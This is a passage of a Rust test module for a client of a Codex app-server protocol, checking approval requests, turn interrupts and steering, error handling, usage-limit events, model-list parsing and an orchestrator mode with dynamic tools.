            other => panic!("{other:?}"),
        };
        assert_eq!(ask("item/commandExecution/requestApproval", json!({"command": command})), command);
        let reason = "needs network\nand disk";
        assert_eq!(ask("item/commandExecution/requestApproval", json!({"command": command, "reason": reason})), format!("{command} ({reason})"));
        for method in ["item/fileChange/requestApproval", "item/permissions/requestApproval"] {
            assert_eq!(ask(method, json!({"reason": command})), command);
        }
    }

    #[test]
    fn numeric_request_ids_keep_their_type_in_the_answer() {
        let mut codex = primed();
        codex.line(r#"{"id":77,"method":"item/fileChange/requestApproval","params":{"reason":"edit"}}"#);
        let answer = codex.command(BrainCommand::Approve { id: ApprovalId("77".into()), allow: true, always: false });
        assert_eq!(sent(&answer)[0]["id"], 77);
    }

    #[test]
    fn interrupt_and_steer_use_the_running_turn() {
        let mut codex = primed();
        let stop = &sent(&codex.command(BrainCommand::Interrupt))[0];
        assert_eq!((stop["method"].as_str(), stop["params"]["turnId"].as_str()), (Some("turn/interrupt"), Some("turn-1")));
        let steer = &sent(&codex.command(BrainCommand::Steer("also".into())))[0];
        assert_eq!((steer["method"].as_str(), steer["params"]["expectedTurnId"].as_str()), (Some("turn/steer"), Some("turn-1")));
        // With no turn running, interrupt does nothing and a steer starts a turn.
        let mut idle = codex_idle();
        assert!(idle.command(BrainCommand::Interrupt).writes.is_empty());
        assert_eq!(sent(&idle.command(BrainCommand::Steer("hi".into())))[0]["method"], "turn/start");
    }

    #[test]
    fn a_rejected_request_ends_the_turn() {
        let ends = |events: &[BrainEvent]| matches!(events, [BrainEvent::Error { .. }, BrainEvent::TurnDone { .. }]);
        // turn/start: the turn is over and the next message starts another.
        let mut codex = codex_idle();
        codex.command(BrainCommand::SendUser("go".into()));
        let step = codex.line(r#"{"id":3,"error":{"message":"bad model"}}"#);
        assert!(ends(&step.events), "{:?}", step.events);
        assert_eq!(sent(&codex.command(BrainCommand::SendUser("again".into())))[0]["method"], "turn/start");
        // thread/resume: the waiting message's turn ends, and the next one starts a fresh thread.
        let mut resumed = self::codex(Some("gone"));
        resumed.command(BrainCommand::SendUser("go".into()));
        resumed.init();
        resumed.line(r#"{"id":1,"result":{}}"#);
        let step = resumed.line(r#"{"id":2,"error":{"message":"no rollout found"}}"#);
        assert!(ends(&step.events), "{:?}", step.events);
        let next = resumed.command(BrainCommand::SendUser("again".into()));
        assert_eq!(sent(&next)[0]["method"], "thread/start");
        assert_eq!(sent(&resumed.line(r#"{"id":3,"result":{"thread":{"id":"th-2"}}}"#))[0]["params"]["input"][0]["text"], "again");
        // A rejected steer leaves the running turn alone.
        let mut codex = primed();
        codex.command(BrainCommand::Steer("also".into()));
        let id = codex.next_id;
        let step = codex.line(&json!({"id": id, "error": {"message": "no"}}).to_string());
        assert!(matches!(step.events.as_slice(), [BrainEvent::Error { .. }]), "{:?}", step.events);
    }

    #[test]
    fn stop_works_before_the_turn_has_an_id() {
        // Before the thread: the message is dropped and the turn ends.
        let mut fresh = self::codex(None);
        fresh.command(BrainCommand::SendUser("go".into()));
        let step = fresh.command(BrainCommand::Interrupt);
        assert!(step.writes.is_empty() && matches!(step.events.as_slice(), [BrainEvent::TurnDone { .. }]), "{:?}", step.events);
        // After turn/start and before its id: interrupted as soon as the id is known.
        let mut codex = codex_idle();
        codex.command(BrainCommand::SendUser("go".into()));
        assert!(codex.command(BrainCommand::Interrupt).writes.is_empty());
        let step = codex.line(r#"{"id":3,"result":{"turn":{"id":"turn-7"}}}"#);
        let stop = &sent(&step)[0];
        assert_eq!((stop["method"].as_str(), stop["params"]["turnId"].as_str()), (Some("turn/interrupt"), Some("turn-7")));
        assert!(codex.line(r#"{"method":"turn/started","params":{"turn":{"id":"turn-7"}}}"#).writes.is_empty(), "once");
    }

    fn codex_idle() -> Codex {
        let mut codex = codex(None);
        codex.init();
        codex.line(r#"{"id":1,"result":{}}"#);
        codex.line(r#"{"id":2,"result":{"thread":{"id":"th-1"}}}"#);
        codex
    }

    #[test]
    fn a_usage_limit_is_a_limit_hit_once() {
        let mut codex = primed();
        let events: Vec<_> = fixture("codex-limit.jsonl").lines().flat_map(|l| codex.line(l).events).collect();
        assert_eq!(events[0], BrainEvent::LimitHit { reset: None });
        assert!(matches!(events[1], BrainEvent::TurnDone { .. }));
        assert_eq!(events.len(), 2, "the failed turn does not add an error: {events:?}");
        // A later turn can fail again.
        codex.line(r#"{"method":"turn/started","params":{"turn":{"id":"turn-3"}}}"#);
        let step = codex.line(r#"{"method":"error","params":{"willRetry":false,"error":{"message":"boom"}}}"#);
        assert!(matches!(&step.events[0], BrainEvent::Error { message, .. } if message == "boom"));
        assert!(codex.line(r#"{"method":"error","params":{"willRetry":true,"error":{"message":"again"}}}"#).events.is_empty());
    }

    #[test]
    fn unhandled_server_requests_are_refused_not_left_hanging() {
        let mut codex = primed();
        let step = codex.line(r#"{"id":"x","method":"item/unknown","params":{}}"#);
        assert!(step.events.is_empty());
        assert_eq!(sent(&step)[0]["error"]["code"], -32601);
        assert_eq!(sent(&codex.line(r#"{"id":"y","method":"mcpServer/elicitation/request","params":{}}"#))[0]["result"]["action"], "decline");
    }

    #[test]
    fn the_model_list_skips_hidden_models() {
        let reply: Value = serde_json::from_str(&fixture("codex-models.json")).unwrap();
        assert_eq!(parse_models(&reply["result"]), [ModelInfo {
            text_only: false,
            id: "gpt-5.1-codex".into(), name: "GPT-5.1 Codex".into(), efforts: vec!["low".into(), "medium".into(), "high".into()],
            default_effort: Some("medium".into()), is_default: true,
        }]);
    }

    /// Shapes from `codex app-server generate-json-schema --experimental` (codex-cli 0.177.3).
    #[test]
    fn the_orchestrator_starts_anew_with_dynamic_tools_no_shell_and_no_user_servers() {
        let mut launch = codex(Some("th-old")).launch;
        (launch.tools, launch.isolate, launch.model) = (true, true, "gpt-6-luna".into());
        let mut codex = Codex::new(launch);
        assert_eq!(sent(&codex.init())[0]["params"]["capabilities"]["experimentalApi"], true);
        assert_eq!(sent(&codex.line(r#"{"id":1,"result":{}}"#))[1]["method"], "config/read");
        let start = sent(&codex.line(r#"{"id":2,"result":{"config":{"mcp_servers":{"figma":{}}}}}"#));
        let params = &start[0]["params"];
        assert_eq!(start[0]["method"], "thread/start", "resume takes no tools, so a saved session is not resumed");
        assert_eq!((params["model"].as_str(), params["environments"].clone(), params["baseInstructions"].as_str()), (Some("gpt-6-luna"), json!([]), Some("You orchestrate.")));
        assert_eq!(params["dynamicTools"].as_array().unwrap().iter().map(|t| t["name"].as_str().unwrap()).collect::<Vec<_>>(), ["look", "act", "ask"]);
        assert_eq!(params["config"], json!({"mcp_servers.figma.enabled": false}));
        codex.line(r#"{"id":3,"result":{"thread":{"id":"th-1"}}}"#);
        codex.command(BrainCommand::SendUser("go".into()));
        codex.line(r#"{"id":4,"result":{"turn":{"id":"turn-1"}}}"#);
        let step = codex.line(r#"{"id":"srv","method":"item/tool/call","params":{"callId":"c1","tool":"act","arguments":{"actions":[]},"threadId":"th-1","turnId":"turn-1"}}"#);
        let [BrainEvent::Tool { id, tool: Tool::Act, .. }] = step.events.as_slice() else { panic!("{:?}", step.events) };
        let reply = codex.command(BrainCommand::ToolReply { id: id.clone(), reply: ToolReply { end: true, ..ToolReply::ok("done") } });
        assert_eq!(sent(&reply)[0], json!({"id": "srv", "result": {"contentItems": [{"type": "inputText", "text": "done"}], "success": true}}));
        let after = sent(&codex.line(r#"{"method":"item/completed","params":{"item":{"type":"dynamicToolCall","id":"c1"}}}"#));
        assert_eq!(after[0]["method"], "turn/interrupt", "once the result is recorded, no further model call");
    }

    /// A codex with the orchestrator's tools, in a running turn.
    fn acting() -> Codex {
        let mut codex = codex(None);
        codex.launch.tools = true;
        codex.init();
        codex.line(r#"{"id":1,"result":{}}"#);
        codex.line(r#"{"id":2,"result":{"thread":{"id":"th-1"}}}"#);
        codex.command(BrainCommand::SendUser("go".into()));
        codex.line(r#"{"id":3,"result":{"turn":{"id":"turn-1"}}}"#);
        codex
    }

    /// One `act` call, its reply and its completed item: whether that interrupted the turn.
    fn act(codex: &mut Codex, call: &str, ok: bool) -> bool {
        let step = codex.line(&json!({"id": call, "method": "item/tool/call", "params": {"callId": call, "tool": "act", "arguments": {}}}).to_string());
        let [BrainEvent::Tool { id, .. }] = step.events.as_slice() else { panic!("{:?}", step.events) };
        codex.command(BrainCommand::ToolReply { id: id.clone(), reply: ToolReply { text: "r".into(), ok, end: true, image: None } });
        let after = codex.line(&json!({"method": "item/completed", "params": {"item": {"type": "dynamicToolCall", "id": call}}}).to_string());
        sent(&after).iter().any(|w| w["method"] == "turn/interrupt")
    }

    #[test]
    fn a_failure_keeps_the_turn_open_for_the_model_to_say_so() {
        let mut codex = acting();
        assert!(!act(&mut codex, "c1", false));
        assert!(!act(&mut codex, "c2", true), "a later success does not end it");
        codex.line(r#"{"method":"turn/completed","params":{"turn":{"status":"completed"}}}"#);
        codex.command(BrainCommand::SendUser("again".into()));
        codex.line(r#"{"method":"turn/started","params":{"turn":{"id":"turn-2"}}}"#);
        assert!(act(&mut codex, "c3", true), "the next turn is its own");
    }

    #[test]
    fn a_message_sent_while_an_approval_waits_is_not_cut_off() {
        let mut codex = acting();
        let step = codex.line(r#"{"id":"c1","method":"item/tool/call","params":{"callId":"c1","tool":"act","arguments":{}}}"#);
        let [BrainEvent::Tool { id, .. }] = step.events.as_slice() else { panic!("{:?}", step.events) };
        assert_eq!(sent(&codex.command(BrainCommand::Steer("and close the notes".into())))[0]["method"], "turn/steer");
        codex.command(BrainCommand::ToolReply { id: id.clone(), reply: ToolReply { end: true, ..ToolReply::ok("done") } });
        assert!(codex.line(r#"{"method":"item/completed","params":{"item":{"type":"dynamicToolCall","id":"c1"}}}"#).writes.is_empty());
        codex.line(r#"{"method":"turn/completed","params":{"turn":{"status":"completed"}}}"#);
        codex.command(BrainCommand::SendUser("again".into()));
        codex.line(r#"{"method":"turn/started","params":{"turn":{"id":"turn-2"}}}"#);
        assert!(act(&mut codex, "c2", true), "the next turn ends quietly again");
    }

    #[test]
    fn a_picture_on_disk_goes_to_codex_by_path_and_one_model_says_it_takes_none() {
        let mut codex = codex(None);
        ready(&mut codex, r#"{"id":2,"result":{"thread":{"id":"t"}}}"#);
        let files = vec![super::files::Part::Image { mime: "image/png", data: vec![1], path: Some("/tmp/a.png".into()) }];
        let turn = &sent(&codex.command(BrainCommand::SendUser(crate::brain::Prompt { text: "look".into(), files })))[0];
        assert_eq!(turn["params"]["input"], json!([{"type": "localImage", "path": "/tmp/a.png"}, {"type": "text", "text": "look"}]));
        let models = parse_models(&json!({"data": [{"model": "spark", "inputModalities": ["text"]}, {"model": "full"}]}));
        assert_eq!(models.iter().map(|m| m.text_only).collect::<Vec<_>>(), [true, false]);
    }
}
